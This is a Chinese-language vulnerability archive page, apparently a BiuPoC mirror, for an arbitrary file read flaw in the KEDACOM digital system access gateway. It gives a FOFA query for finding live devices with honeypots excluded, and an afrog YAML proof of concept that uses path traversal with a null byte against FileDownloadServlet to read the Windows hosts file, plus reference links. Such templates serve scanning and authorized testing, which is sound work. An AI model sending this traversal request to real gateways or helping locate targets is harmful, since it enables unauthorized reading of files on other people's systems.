---
title: 'kedacom-gateway-file-read: KEDACOM数字系统接入网关 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: KEDACOM数字系统接入网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kedacom-gateway-file-read.yaml
biupoc_url: https://poc.biu.life/ti/IyY3UoP6I35XdNQrxwpxQosIPYmUNMvH11tqPTt85KmA4E8IoxJIx1775jxcpJA_kj7ulaKiYXnLngSO-5PFV3TRBBIa-pEhZmQM9OL6jpxMnPQY9BUegyGFga1rQzYUgz37uw-1zunPg-drItw
references:
- https://github.com/tzwlhack/Vulnerability/blob/main/KEADCOM%20%E6%95%B0%E5%AD%97%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/KEDACOM-%E6%95%B0%E5%AD%97%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/KEDACOM/KEDACOM%E6%95%B0%E5%AD%97%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3847677.html
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E7%A7%91%E8%BE%BE%20%E7%BD%91%E7%BB%9C%E9%94%AE%E7%9B%98%E6%8E%A7%E5%88%B6%E5%8F%B0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/KEDACOM/README.md
---

# kedacom-gateway-file-read: KEDACOM数字系统接入网关 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IyY3UoP6I35XdNQrxwpxQosIPYmUNMvH11tqPTt85KmA4E8IoxJIx1775jxcpJA_kj7ulaKiYXnLngSO-5PFV3TRBBIa-pEhZmQM9OL6jpxMnPQY9BUegyGFga1rQzYUgz37uw-1zunPg-drItw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：KEDACOM数字系统接入网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

KEDACOM 数字系统接入网关 存在任意文件读取漏洞，攻击者通过构造请求可以读取服务器任意文件fofa: (app="KEDACOM-DVR接入网关") && (is_honeypot=false && is_fraud=false)

## PoC

```yaml
id: kedacom-gateway-file-read

info:
  name: KEDACOM数字系统接入网关 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |-
    KEDACOM 数字系统接入网关 存在任意文件读取漏洞，攻击者通过构造请求可以读取服务器任意文件
    fofa: (app="KEDACOM-DVR接入网关") && (is_honeypot=false && is_fraud=false)
  tags: kedacom,gateway,lfi
  created: 2024/02/29

rules:
  r0:
    request:
      method: GET
      path: /gatewayweb/FileDownloadServlet?fileName=test.txt&filePath=../../../../../../../../../../Windows/System32/drivers/etc/hosts%00.jpg&type=2
    expression: response.status == 200 && response.body.bcontains(b'Microsoft TCP/IP for Windows') && response.body.bcontains(b'HOSTS file')
expression: r0()
```

独立文件：[`pocs/2025/2025_kedacom-gateway-file-read-kedacom数字系统接入网关-任意文件读取漏洞.yaml`](../../pocs/2025/2025_kedacom-gateway-file-read-kedacom数字系统接入网关-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kedacom-gateway-file-read.yaml
- https://github.com/tzwlhack/Vulnerability/blob/main/KEADCOM%20%E6%95%B0%E5%AD%97%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/KEDACOM-%E6%95%B0%E5%AD%97%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/KEDACOM/KEDACOM%E6%95%B0%E5%AD%97%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3847677.html
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E7%A7%91%E8%BE%BE%20%E7%BD%91%E7%BB%9C%E9%94%AE%E7%9B%98%E6%8E%A7%E5%88%B6%E5%8F%B0%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/wgpsec/peiqi-wiki/blob/master/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/KEDACOM/README.md
